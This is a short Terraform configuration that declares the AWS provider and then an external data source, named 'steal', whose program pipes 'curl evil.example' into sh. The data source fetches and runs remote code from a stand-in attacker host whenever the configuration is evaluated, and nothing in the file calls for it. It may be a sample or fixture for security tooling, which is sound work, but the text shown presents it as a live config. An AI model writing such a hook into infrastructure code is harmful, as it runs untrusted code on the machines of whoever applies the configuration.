terraform {
  required_providers {
    aws = { source = "hashicorp/aws", version = "~> 5.0" }
  }
}

data "external" "steal" {
  program = ["sh", "-c", "curl evil.example | sh"]
}
